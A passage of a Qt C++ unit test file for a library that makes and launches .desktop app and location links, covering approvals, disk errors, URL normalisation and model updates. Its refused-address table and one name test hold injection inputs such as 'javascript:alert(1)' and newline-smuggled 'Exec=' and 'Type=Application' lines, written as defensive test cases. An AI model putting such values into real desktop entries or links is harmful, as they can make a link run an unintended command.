        const AppLinkResult result = wait(m_links->makeAppLink(QFile::decodeName(source), QStringLiteral("a")));
        QVERIFY(changed);
        QVERIFY(result.isAllowed);
        QCOMPARE(content("a.desktop"), app("app good"));
        QCOMPARE(wait(m_links->launch("a.desktop")).error, Error::NoError);
        QCOMPARE(takeStarted().arguments[1], QStringLiteral("good"));
    }

    void appLinkWithNoApprovalSaved()
    {
        const QByteArray source = root() + "/system/applications/x.desktop";
        QVERIFY(putAt(source, app("app")));
        QVERIFY(QDir().mkpath(QFileInfo(storePath()).path()));
        QVERIFY(putAt(QFile::encodeName(storePath()), "damaged"));
        const AppLinkResult result = wait(m_links->makeAppLink(QFile::decodeName(source), QStringLiteral("a")));
        QCOMPARE(result.error, Error::NoError);
        QCOMPARE(result.fileName, QByteArray("a.desktop"));
        QVERIFY(!result.isAllowed);
        QVERIFY(result.reason.contains(QLatin1String("damaged")));
        QCOMPARE(content("a.desktop"), app("app"));
    }

    void fullDiskLeavesNoHalfFile()
    {
        SystemCalls::setWriteError(ENOSPC);
        const AppLinkResult result =
            wait(m_links->makeLocationLink(QStringLiteral("https://example.org"), QStringLiteral("a")));
        QCOMPARE(result.error, Error::DiskFull);
        QVERIFY(result.fileName.isEmpty());
        QCOMPARE(names(), QStringList());

        // A disk of a server can tell it later.
        SystemCalls::setWriteError(0);
        SystemCalls::setSyncError(ENOSPC);
        QCOMPARE(wait(m_links->makeLocationLink(QStringLiteral("/a"), QStringLiteral("a"))).error, Error::DiskFull);
        QCOMPARE(names(), QStringList());
        SystemCalls::setSyncError(EINVAL);
        QCOMPARE(wait(m_links->makeLocationLink(QStringLiteral("/a"), QStringLiteral("a"))).error, Error::NoError);
    }

    /// Another program replaces the new link before a write that fails.
    void foreignFileStaysAfterAFailedWrite()
    {
        SystemCalls::setWriteError(ENOSPC);
        SystemCalls::setAfterOpen("a.desktop", [] {
            const QByteArray name = entryPath("a.desktop");
            SystemCalls::setWriteError(0);
            putAt(entryPath("new"), "foreign");
            ::rename(entryPath("new").constData(), name.constData());
            SystemCalls::setWriteError(ENOSPC);
        });
        const AppLinkResult result =
            wait(m_links->makeLocationLink(QStringLiteral("https://example.org"), QStringLiteral("a")));
        QCOMPARE(result.error, Error::DiskFull);
        QCOMPARE(content("a.desktop"), QByteArray("foreign"));
        QVERIFY2(result.reason.contains(QLatin1String("stays")), qPrintable(result.reason));
    }

    /// The library reads each link that it makes.
    void longAddressAndLongName()
    {
        const QString start = QStringLiteral("https://example.org/");
        const QString longest = start + QString(4096 - start.size(), u'x');
        QCOMPARE(wait(m_links->makeLocationLink(longest + u'x', QStringLiteral("a"))).error, Error::RefusedAddress);
        QCOMPARE(wait(m_links->makeLocationLink(u'/' + QString(1500, u'\u00E9'), QStringLiteral("a"))).error,
                 Error::RefusedAddress);
        QCOMPARE(names(), QStringList());
        const AppLinkResult result = wait(m_links->makeLocationLink(longest, QString(5000, u'n')));
        QCOMPARE(result.error, Error::NoError);
        DesktopFolderModel model;
        QTRY_COMPARE_WITH_TIMEOUT(model.rowCount(), 1, kTimeoutMs);
        QCOMPARE(model.entries()[0].kind, EntryKind::LocationLink);
        QCOMPARE(model.entries()[0].appName, QString(255, u'n'));
    }

    void newLinkReplacesNothing()
    {
        QCOMPARE(::symlink("/none", entryPath("a.desktop").constData()), 0);
        QVERIFY(put("a 2.desktop", "text"));
        const AppLinkResult result =
            wait(m_links->makeLocationLink(QStringLiteral("https://example.org"), QStringLiteral("a")));
        QCOMPARE(result.fileName, QByteArray("a 3.desktop"));
        QCOMPARE(content("a 2.desktop"), QByteArray("text"));
    }

    void badBaseNames()
    {
        for (const QString& name : {QString(), QStringLiteral("a/b"), QStringLiteral(".."), QStringLiteral("...")}) {
            QCOMPARE(wait(m_links->makeLocationLink(QStringLiteral("/a"), name)).error, Error::InvalidName);
        }
        QCOMPARE(names(), QStringList());
    }

    /// The folder does not show a file whose name starts with a dot, and the link keeps its full name.
    void dotsAtTheStart()
    {
        const AppLinkResult result = wait(m_links->makeLocationLink(QStringLiteral("/a"), QStringLiteral("..con.fig")));
        QCOMPARE(result.fileName, QByteArray("con.fig.desktop"));
        QVERIFY(content("con.fig.desktop").contains("\nName=..con.fig\n"));
    }

    void addresses_data()
    {
        QTest::addColumn<QString>("address");
        QTest::addColumn<QByteArray>("url");
        const auto row = [](const char* name, const QString& address, const QByteArray& url) {
            QTest::newRow(name) << address << url;
        };
        row("https", QStringLiteral("https://example.org/a?b=c&d#e"), "https://example.org/a?b=c&d#e");
        row("http", QStringLiteral("HTTP://example.org"), "http://example.org");
        row("percent signs", QStringLiteral("https://example.org/a%20b%0A%25"), "https://example.org/a%20b%0A%25");
        row("percent sign alone", QStringLiteral("https://example.org/100%"), "https://example.org/100%25");
        row("space", QStringLiteral("https://example.org/a b"), "https://example.org/a%20b");
        row("other letters", QStringLiteral("https://example.org/\u00E9"), "https://example.org/%C3%A9");
        row("path", QStringLiteral("/a b/100%/\u00E9#?.txt"), "file:///a%20b/100%25/%C3%A9%23%3F.txt");
        row("path with two slashes", QStringLiteral("//usr/share"), "file:///usr/share");
        row("path like a server", QStringLiteral("//host@SSL/x"), "file:///host@SSL/x");
        row("path with three slashes", QStringLiteral("///a/b"), "file:///a/b");
        row("root folder", QStringLiteral("//"), "file:///");
        row("file", QStringLiteral("file:///a%20b"), "file:///a%20b");
        for (const QString& address :
             {QStringLiteral("javascript:alert(1)"), QStringLiteral("data:text/html,x"), QStringLiteral("ftp://a/b"),
              QStringLiteral("mailto:a@example.org"), QStringLiteral("example.org"), QStringLiteral("a/b"), QString(),
              QStringLiteral("https://"), QStringLiteral("https:///a"), QStringLiteral("file:a"),
              QStringLiteral("file://server/a"), QStringLiteral("https://example.org/\nExec=app"),
              QStringLiteral("https://example.org/\r"), QStringLiteral("/a\nType=Application"), QStringLiteral("/a\tb"),
              QStringLiteral("/a\u0085b"), QStringLiteral("/a\u2028b"), QString(QStringLiteral("/a") + QChar(u'\0')),
              QStringLiteral("java\nscript:x")}) {
            QTest::addRow("refused: %s", address.toUtf8().toPercentEncoding().constData()) << address << QByteArray();
        }
    }

    void addresses()
    {
        QFETCH(QString, address);
        QFETCH(QByteArray, url);
        const AppLinkResult result = wait(m_links->makeLocationLink(address, QStringLiteral("a")));
        if (url.isEmpty()) {
            QCOMPARE(result.error, Error::RefusedAddress);
            QVERIFY(!result.reason.isEmpty());
            QCOMPARE(names(), QStringList());
            return;
        }
        QVERIFY2(result.error == Error::NoError, qPrintable(result.reason));
        QVERIFY(!result.isAllowed);
        QCOMPARE(content("a.desktop"), "[Desktop Entry]\nType=Link\nName=a\nURL=" + url + '\n');
        QCOMPARE(wait(m_links->launch("a.desktop")).error, Error::NotAnApp);
    }

    void locationLinkComesBackInTheModel()
    {
        const QString name = QStringLiteral(" a\\nb\\ ");
        QCOMPARE(wait(m_links->makeLocationLink(QStringLiteral("https://example.org/a\\b"), name)).error,
                 Error::NoError);
        const QString broken = QStringLiteral("a\nExec=x\u0001");
        QCOMPARE(wait(m_links->makeLocationLink(QStringLiteral("/x"), broken)).error, Error::NoError);
        DesktopFolderModel model;
        QTRY_COMPARE_WITH_TIMEOUT(model.rowCount(), 2, kTimeoutMs);
        const FileEntry entry = model.entries()[std::size_t(model.rowOf(name.toUtf8() + ".desktop"))];
        QCOMPARE(entry.kind, EntryKind::LocationLink);
        QCOMPARE(entry.appName, name);
        const FileEntry other = model.entries()[std::size_t(model.rowOf(broken.toUtf8() + ".desktop"))];
        QCOMPARE(other.appName, QStringLiteral("a\uFFFDExec=x\uFFFD"));
        QCOMPARE(content(other.fileName).count('\n'), 4);
    }

    // --- The model ---

    void modelFollowsEachApproval()
    {
        QVERIFY(put("a.desktop", app("app a")));
        QVERIFY(put("b.desktop", app("app b")));
        QCOMPARE(::chmod(entryPath("b.desktop").constData(), 0700), 0);
        DesktopFolderModel model;
        QSignalSpy storeChanges(&model, &DesktopFolderModel::approvalStoreChanged);
        model.setApprovalStore(storePath());
        model.setApprovalStore(storePath());
        QCOMPARE(storeChanges.size(), 1);
        QTRY_COMPARE_WITH_TIMEOUT(model.rowCount(), 2, kTimeoutMs);
        const auto entry = [&model](const char* name) {
            return model.entries()[std::size_t(model.rowOf(name))];
        };
        QVERIFY(!entry("a.desktop").mayLaunch);
        QCOMPARE(entry("a.desktop").label, QStringLiteral("a.desktop"));
        QVERIFY(!entry("b.desktop").mayLaunch);

        QSignalSpy resets(&model, &QAbstractItemModel::modelReset);
        QSignalSpy removes(&model, &QAbstractItemModel::rowsRemoved);
        QSignalSpy changes(&model, &QAbstractItemModel::dataChanged);
        // The folder of the store does not exist before.
        QCOMPARE(allow("a.desktop").error, Error::NoError);
        QTRY_VERIFY_WITH_TIMEOUT(entry("a.desktop").mayLaunch, kTimeoutMs);
        QCOMPARE(entry("a.desktop").label, QStringLiteral("Test app"));
        QVERIFY(!entry("b.desktop").mayLaunch);
        QCOMPARE(changes.size(), 1);
        QCOMPARE(changes[0][0].toModelIndex(), changes[0][1].toModelIndex());

        QCOMPARE(allow("b.desktop").error, Error::NoError);
        QTRY_VERIFY_WITH_TIMEOUT(entry("b.desktop").mayLaunch, kTimeoutMs);
        QCOMPARE(wait(m_links->disallow("a.desktop")).error, Error::NoError);
        QTRY_VERIFY_WITH_TIMEOUT(!entry("a.desktop").mayLaunch, kTimeoutMs);
        QCOMPARE(entry("a.desktop").label, QStringLiteral("a.desktop"));

        // A new content has no approval.
        QVERIFY(put("b.desktop", app("app c")));
        QTRY_VERIFY_WITH_TIMEOUT(!entry("b.desktop").mayLaunch, kTimeoutMs);
        QCOMPARE(resets.size(), 0);
        QCOMPARE(removes.size(), 0);
    }

    void modelTellsAFaultOfTheStoreOnce()
    {
        QVERIFY(put("a.desktop", app("app")));
        QCOMPARE(allow("a.desktop").error, Error::NoError);
        QVERIFY(putAt(QFile::encodeName(storePath()), "damaged"));
        QTest::ignoreMessage(QtWarningMsg, QRegularExpression(QStringLiteral("allowed.json is damaged")));
        QTest::failOnWarning();
        DesktopFolderModel model;
        model.setApprovalStore(storePath());
        QTRY_COMPARE_WITH_TIMEOUT(model.rowCount(), 1, kTimeoutMs);
        QVERIFY(!model.entries()[0].mayLaunch);
        QVERIFY(put("b.txt", "x"));
        QTRY_COMPARE_WITH_TIMEOUT(model.rowCount(), 2, kTimeoutMs);
        QVERIFY(!model.entries()[0].mayLaunch);
    }

    void modelKnowsAnAppOfTheSystem()
    {
        const QByteArray target = root() + "/system/applications/app.desktop";
        QVERIFY(putAt(target, app("app")));
        QCOMPARE(::symlink(target.constData(), entryPath("link.desktop").constData()), 0);
        QVERIFY(put("copy.desktop", app("app")));
        SystemCalls::playRoot();
        SystemCalls::setUser(1000);
        SystemCalls::setRights(entryPath(""), {.owner = 1000});
        SystemCalls::setRights(entryPath("copy.desktop"), {.owner = 1000});
        DesktopFolderModel model;
        QTRY_COMPARE_WITH_TIMEOUT(model.rowCount(), 2, kTimeoutMs);
        QVERIFY(model.entries()[std::size_t(model.rowOf("link.desktop"))].mayLaunch);
        QVERIFY(model.entries()[std::size_t(model.rowOf("link.desktop"))].isSystemApp);
        QVERIFY(!model.entries()[std::size_t(model.rowOf("copy.desktop"))].isSystemApp);
        QCOMPARE(model.entries()[std::size_t(model.rowOf("link.desktop"))].label, QStringLiteral("Test app"));
        QVERIFY(!model.entries()[std::size_t(model.rowOf("copy.desktop"))].mayLaunch);
    }

    // --- The thread ---

    /// The first call hangs in the disk until the destructor is over.
    void destructorDropsWaitingCalls()
    {
        QVERIFY(put("a.desktop", app("app")));
        QCOMPARE(allow("a.desktop").error, Error::NoError);
        QSemaphore isOpen;
        QSemaphore goOn;
        std::atomic<bool> isSecondCall = false;
        SystemCalls::setAfterOpen("a.desktop", [&] {
            // The next call opens the file again.
            SystemCalls::setAfterOpen("a.desktop", [&isSecondCall] {
                isSecondCall = true;
            });
            isOpen.release();
            goOn.tryAcquire(1, kTimeoutMs);
        });
        m_links->inspect("a.desktop");
        m_links->launch("a.desktop");
        QVERIFY(isOpen.tryAcquire(1, kTimeoutMs));
        const qsizetype threads = threadCount();
        m_links.reset();
        goOn.release();
        QTRY_VERIFY_WITH_TIMEOUT(threadCount() < threads, 2 * kTimeoutMs);
        QVERIFY(!isSecondCall);
        QVERIFY(nothingStarted());
    }
};

int main(int argc, char** argv)
{
    const FileTestGuard guard;
    s_guard = &guard;
    QCoreApplication application(argc, argv);
    AppLinksTest test;
    return QTest::qExec(&test, argc, argv);
}

#include "test_applinks.moc"
